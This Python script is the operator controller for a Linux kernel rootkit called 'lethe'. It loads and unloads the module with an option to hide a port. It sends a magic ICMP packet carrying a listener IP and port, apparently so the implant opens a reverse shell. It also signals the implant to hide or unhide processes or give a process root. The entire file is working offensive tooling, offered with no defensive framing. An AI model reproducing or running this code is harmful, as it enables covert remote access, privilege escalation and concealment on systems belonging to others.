#!/usr/bin/env python3

"""
REVERSE SHELL TRIGGER XD

@SUNSHINE
"""

import argparse
import os
import signal
import socket
import struct

MODULE = "lethe"
KO = "./lethe.ko"
COOKIE = bytes([0xde, 0xad, 0xbe, 0xef, 0xca, 0xfe, 0xba, 0xbe])

def _icmp_checksum(data):
    if len(data) % 2:
        data += b'\x00'
    words = struct.unpack('!%dH' % (len(data) // 2), data)
    s = sum(words)
    s = (s >> 16) + (s & 0xffff)
    return (~(s + (s >> 16))) & 0xffff

def _send_magic(target, lhost, lport):
    ip_bytes = socket.inet_aton(lhost)
    port_bytes = struct.pack('!H', lport)
    payload = COOKIE + ip_bytes + port_bytes

    hdr = struct.pack('!BBHHH', 8, 0, 0, os.getpid() & 0xffff, 1)
    hdr = hdr[:2] + struct.pack('!H', _icmp_checksum(hdr + payload)) + hdr[4:]

    s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
    s.sendto(hdr + payload, (target, 0))
    s.close()

def cmd_load(args):
    params = []
    if args.port: params.append(f"hide_port={args.port}")
    if args.window: params.append("use_window=1")
    os.system("insmod %s %s" % (KO, " ".join(params)))

def cmd_unload(_args):
    os.system("rmmod " + MODULE)

def cmd_shell(args):
    _send_magic(args.target, args.lhost, args.lport)

def cmd_hide(args):
    os.kill(args.pid, signal.SIGPWR)

def cmd_unhide(args):
    os.kill(args.pid, signal.SIGURG)

def cmd_root(args):
    os.kill(args.pid, signal.SIGWINCH)

def main():
    p = argparse.ArgumentParser(prog="cmd.py", add_help=True)
    sub = p.add_subparsers(dest="cmd", required=True)

    l = sub.add_parser("load")
    l.add_argument("--port", type=int, default=0, metavar="N")
    l.add_argument("--window", action="store_true")

    sub.add_parser("unload")
    sh = sub.add_parser("shell")
    sh.add_argument("target", metavar="target-ip")
    sh.add_argument("lhost", metavar="lhost")
    sh.add_argument("lport", type=int, metavar="lport")
    hi = sub.add_parser("hide")
    hi.add_argument("pid", type=int)
    uh = sub.add_parser("unhide")
    uh.add_argument("pid", type=int)
    rt = sub.add_parser("root")
    rt.add_argument("pid", type=int)

    args = p.parse_args()

    dispatch = {
        "load": cmd_load,
        "unload": cmd_unload,
        "shell": cmd_shell,
        "hide": cmd_hide,
        "unhide": cmd_unhide,
        "root": cmd_root,
    }
    dispatch[args.cmd](args)


if __name__ == "__main__":
    main()
